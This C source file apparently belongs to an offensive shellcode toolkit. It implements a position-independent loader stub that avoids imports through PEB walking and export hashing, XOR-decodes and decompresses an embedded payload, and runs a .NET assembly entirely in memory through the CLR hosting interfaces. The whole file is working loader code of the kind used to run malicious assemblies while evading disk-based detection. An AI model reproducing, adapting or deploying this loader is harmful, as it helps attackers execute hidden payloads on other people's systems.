/*
 * dotnet.c — .NET assembly loader stub (x86 and x64)
 *
 * Uses the CLR hosting API (ICLRMetaHost / ICLRRuntimeInfo / ICorRuntimeHost)
 * to load and execute a .NET assembly from an in-memory byte array.
 * No CRT, no imports — everything is resolved at runtime from kernel32
 * and mscoree.dll via PEB walking and export hashing.
 *
 * Build (see stubs/build.sh):
 *   x64: x86_64-w64-mingw32-gcc  -Os -nostdlib -fno-stack-protector \
 *            -fPIC -mno-sse -fno-asynchronous-unwind-tables            \
 *            -D_WIN64 -o dotnet.x64.o -c dotnet.c
 *   x86: i686-w64-mingw32-gcc    -Os -nostdlib -fno-stack-protector \
 *            -fPIC -fno-asynchronous-unwind-tables                      \
 *            -o dotnet.x86.o -c dotnet.c
 */

#include "loader.h"

/* ── minimal COM / CLR hosting types ─────────────────────────────────────── */

typedef struct IUnknown IUnknown;
typedef struct IUnknownVtbl {
    uptr (*QueryInterface)(IUnknown*, const u8*, void**);
    u32  (*AddRef)        (IUnknown*);
    u32  (*Release)       (IUnknown*);
} IUnknownVtbl;
struct IUnknown { IUnknownVtbl *lpVtbl; };

/* HRESULT helpers */
typedef i32 HRESULT;
#define S_OK          ((HRESULT)0)
#define SUCCEEDED(hr) ((hr) >= 0)

/* SAFEARRAY (we build one manually to pass the assembly bytes) */
typedef struct {
    u16  cDims;
    u16  fFeatures;
    u32  cbElements;
    u32  cLocks;
    void *pvData;
    struct { uptr cElements; i32 lLbound; } rgsabound[1];
} SAFEARRAY;

/* VARIANT (minimal — we only need VT_EMPTY and VT_BSTR response) */
typedef struct {
    u16  vt;
    u16  pad[3];
    union {
        void   *punkVal;
        void   *pbstrVal;
        i32     lVal;
        u64     ullVal;
    };
} VARIANT;
#define VT_EMPTY 0

/*
 * We need three CLR interfaces:
 *   ICLRMetaHost        — enumerate / get runtimes
 *   ICLRRuntimeInfo     — get a specific runtime
 *   ICorRuntimeHost     — load an assembly
 *
 * We only call the methods we need, so we define vtables with just enough
 * slots to reach the target method by index (COM vtables are fixed-layout).
 */

/* ICLRMetaHost vtable — we need slot 3: GetRuntime */
typedef struct ICLRMetaHost ICLRMetaHost;
typedef struct {
    void *QueryInterface;
    void *AddRef;
    void *Release;
    HRESULT (WINAPI *GetRuntime)(ICLRMetaHost*, const u16 *pwzVersion,
                                  const u8 *riid, void **ppRuntime);
    /* ... more slots we don't use */
} ICLRMetaHostVtbl;
struct ICLRMetaHost { ICLRMetaHostVtbl *lpVtbl; };

/* ICLRRuntimeInfo vtable — we need slot 9: GetInterface */
typedef struct ICLRRuntimeInfo ICLRRuntimeInfo;
typedef struct {
    void *slots[9];
    HRESULT (WINAPI *GetInterface)(ICLRRuntimeInfo*, const u8 *rclsid,
                                    const u8 *riid, void **ppUnk);
} ICLRRuntimeInfoVtbl;
struct ICLRRuntimeInfo { ICLRRuntimeInfoVtbl *lpVtbl; };

/* ICorRuntimeHost vtable — we need:
 *   slot 10: Start
 *   slot 11: Stop   (unused but need the slot)
 *   slot 14: GetDefaultDomain -> _AppDomain
 */
typedef struct ICorRuntimeHost ICorRuntimeHost;
typedef struct {
    void *slots[10];
    HRESULT (WINAPI *Start)(ICorRuntimeHost*);
    void    *Stop;
    void    *slots2[2];
    HRESULT (WINAPI *GetDefaultDomain)(ICorRuntimeHost*, IUnknown **pAppDomain);
} ICorRuntimeHostVtbl;
struct ICorRuntimeHost { ICorRuntimeHostVtbl *lpVtbl; };

/*
 * _AppDomain vtable — we need:
 *   slot 40: Load_3    (load from SAFEARRAY of bytes)
 *   _Assembly comes back; we need slot 36 on that: EntryPoint -> MethodInfo
 *   MethodInfo slot 9: Invoke_3
 *
 * Rather than define full vtables for _Assembly / _MethodInfo, we use
 * generic IUnknown + slot-based call via function pointer cast.
 */
typedef HRESULT (WINAPI *fnLoad3)(IUnknown*, SAFEARRAY*, IUnknown**);
typedef HRESULT (WINAPI *fnEntryPoint)(IUnknown*, IUnknown**);
typedef HRESULT (WINAPI *fnInvoke3)(IUnknown*, VARIANT, SAFEARRAY*, VARIANT*);

/* Known vtable slot indices (Windows x64/x86 COM, confirmed against mscorlib) */
#define SLOT_LOAD3       40
#define SLOT_ENTRYPOINT  36
#define SLOT_INVOKE3      9

/* ── GUIDs (hard-coded to avoid any relocation issues) ───────────────────── */
/* CLSID_CLRMetaHost  = {9280188D-0E8E-4867-B30C-7FA83884E8DE} */
static const u8 CLSID_CLRMetaHost[16] = {
    0x8D,0x18,0x80,0x92, 0x8E,0x0E, 0x67,0x48,
    0xB3,0x0C, 0x7F,0xA8,0x38,0x84,0xE8,0xDE
};
/* IID_ICLRMetaHost   = {D332DB9E-B9B3-4125-8207-A14884F53216} */
static const u8 IID_ICLRMetaHost[16] = {
    0x9E,0xDB,0x32,0xD3, 0xB3,0xB9, 0x25,0x41,
    0x82,0x07, 0xA1,0x48,0x84,0xF5,0x32,0x16
};
/* IID_ICLRRuntimeInfo = {BD39D1D2-BA2F-486A-89B0-B4B0CB466891} */
static const u8 IID_ICLRRuntimeInfo[16] = {
    0xD2,0xD1,0x39,0xBD, 0x2F,0xBA, 0x6A,0x48,
    0x89,0xB0, 0xB4,0xB0,0xCB,0x46,0x68,0x91
};
/* CLSID_CorRuntimeHost = {CB2F6723-AB3A-11D2-9C40-00C04FA30A3E} */
static const u8 CLSID_CorRuntimeHost[16] = {
    0x23,0x67,0x2F,0xCB, 0x3A,0xAB, 0xD2,0x11,
    0x9C,0x40, 0x00,0xC0,0x4F,0xA3,0x0A,0x3E
};
/* IID_ICorRuntimeHost = {CB2F6722-AB3A-11D2-9C40-00C04FA30A3E} */
static const u8 IID_ICorRuntimeHost[16] = {
    0x22,0x67,0x2F,0xCB, 0x3A,0xAB, 0xD2,0x11,
    0x9C,0x40, 0x00,0xC0,0x4F,0xA3,0x0A,0x3E
};
/* IID_AppDomain = {05F696DC-2B29-3663-AD8B-C4389CF2A713} */
static const u8 IID_AppDomain[16] = {
    0xDC,0x96,0xF6,0x05, 0x29,0x2B, 0x63,0x36,
    0xAD,0x8B, 0xC4,0x38,0x9C,0xF2,0xA7,0x13
};

/* v4 runtime version string (UTF-16 LE, no NUL — we append it) */
static const u16 CLR_VERSION[] = { 'v','4','.','0','.','3','0','3','1','9', 0 };

/* ── mscoree CLRCreateInstance typedef ───────────────────────────────────── */
typedef HRESULT (WINAPI *fnCLRCreateInstance)(
    const u8 *clsid, const u8 *riid, void **ppInterface);

/* Hash for mscoree.dll and CLRCreateInstance */
#define HASH_CLRCreateInstance 0x4765d5b4u
/* "mscoree.dll" as a char literal — resolved via LoadLibraryA */
static const char MSCOREE[] = {'m','s','c','o','r','e','e','.','d','l','l',0};

/* ── SAFEARRAY builder for byte array ───────────────────────────────────── */
static void sa_init(SAFEARRAY *sa, void *data, u32 len)
{
    sa->cDims           = 1;
    sa->fFeatures       = 0x0200; /* FADF_FIXEDSIZE */
    sa->cbElements      = 1;
    sa->cLocks          = 0;
    sa->pvData          = data;
    sa->rgsabound[0].cElements = len;
    sa->rgsabound[0].lLbound   = 0;
}

/* ── entry point ─────────────────────────────────────────────────────────── */
void __attribute__((section(".text.entry"), noinline))
loader_main(u8 *self_end)
{
    K32 k;
    resolve_k32(&k);

    /* ── parse payload header (identical layout to peload.c) ── */
    u8   *p           = self_end;
    u32   compressed  = *(u32*)p; p += 4;
    u32   orig_size   = *(u32*)p; p += 4;
    u32   payload_len = *(u32*)p; p += 4;
    u8   *payload     = p;        p += payload_len;
    u32   key_len     = *(u32*)p; p += 4;
    u8   *key         = p;

    xor_degarble(payload, payload_len, key, key_len);

    u8 *para;
    HANDLE heap = k.GetProcessHeap();
    if (compressed) {
        para = (u8*)k.HeapAlloc(heap, 0, orig_size);
        if (!para) return;
        if (zlib_decompress(payload, payload_len, para, orig_size) < 0) {
            k.HeapFree(heap, 0, para);
            return;
        }
    } else {
        para = payload;
    }

    /* ── parse para block ── */
    u8 *q        = para;
    u32 argv_len = *(u32*)q; q += 4;
    q           += argv_len;          /* skip argv string */
    u32 asm_len  = *(u32*)q; q += 4;
    u8 *asm_data = q;

    /* ── load mscoree and get CLRCreateInstance ── */
    HANDLE hMscoree = k.LoadLibraryA(MSCOREE);
    if (!hMscoree) goto cleanup;

    fnCLRCreateInstance CLRCreateInstance =
        (fnCLRCreateInstance)k.GetProcAddress(hMscoree, "CLRCreateInstance");
    if (!CLRCreateInstance) goto cleanup;

    /* ── get ICLRMetaHost ── */
    ICLRMetaHost *pMetaHost = NULL;
    if (!SUCCEEDED(CLRCreateInstance(CLSID_CLRMetaHost,
                                     IID_ICLRMetaHost,
                                     (void**)&pMetaHost)))
        goto cleanup;

    /* ── get ICLRRuntimeInfo for v4 ── */
    ICLRRuntimeInfo *pRTInfo = NULL;
    if (!SUCCEEDED(pMetaHost->lpVtbl->GetRuntime(
            pMetaHost, CLR_VERSION, IID_ICLRRuntimeInfo,
            (void**)&pRTInfo)))
        goto cleanup_meta;

    /* ── get ICorRuntimeHost ── */
    ICorRuntimeHost *pHost = NULL;
    if (!SUCCEEDED(pRTInfo->lpVtbl->GetInterface(
            pRTInfo, CLSID_CorRuntimeHost, IID_ICorRuntimeHost,
            (void**)&pHost)))
        goto cleanup_rtinfo;

    /* ── start the runtime ── */
    pHost->lpVtbl->Start(pHost);

    /* ── get default AppDomain ── */
    IUnknown *pDomainUnk = NULL;
    if (!SUCCEEDED(pHost->lpVtbl->GetDefaultDomain(pHost, &pDomainUnk)))
        goto cleanup_host;

    IUnknown *pAppDomain = NULL;
    pDomainUnk->lpVtbl->QueryInterface(
        pDomainUnk, IID_AppDomain, (void**)&pAppDomain);
    pDomainUnk->lpVtbl->Release(pDomainUnk);
    if (!pAppDomain) goto cleanup_host;

    /* ── build SAFEARRAY of assembly bytes ── */
    SAFEARRAY sa;
    sa_init(&sa, asm_data, asm_len);

    /* ── load assembly via _AppDomain.Load_3 ── */
    IUnknown *pAssembly = NULL;
    fnLoad3 load3 = (fnLoad3)(((void***)pAppDomain)[0][SLOT_LOAD3]);
    if (!SUCCEEDED(load3(pAppDomain, &sa, &pAssembly)) || !pAssembly)
        goto cleanup_domain;

    /* ── get entry point (_Assembly.EntryPoint) ── */
    IUnknown *pMethodInfo = NULL;
    fnEntryPoint get_ep =
        (fnEntryPoint)(((void***)pAssembly)[0][SLOT_ENTRYPOINT]);
    if (!SUCCEEDED(get_ep(pAssembly, &pMethodInfo)) || !pMethodInfo)
        goto cleanup_asm;

    /* ── invoke entry point ── */
    VARIANT obj, ret;
    obj.vt = VT_EMPTY;
    ret.vt = VT_EMPTY;
    fnInvoke3 invoke3 =
        (fnInvoke3)(((void***)pMethodInfo)[0][SLOT_INVOKE3]);
    invoke3(pMethodInfo, obj, NULL, &ret);

    pMethodInfo->lpVtbl->Release(pMethodInfo);
cleanup_asm:
    pAssembly->lpVtbl->Release(pAssembly);
cleanup_domain:
    pAppDomain->lpVtbl->Release(pAppDomain);
cleanup_host:
    ((IUnknown*)pHost)->lpVtbl->Release((IUnknown*)pHost);
cleanup_rtinfo:
    ((IUnknown*)pRTInfo)->lpVtbl->Release((IUnknown*)pRTInfo);
cleanup_meta:
    ((IUnknown*)pMetaHost)->lpVtbl->Release((IUnknown*)pMetaHost);
cleanup:
    if (compressed)
        k.HeapFree(heap, 0, para);
}
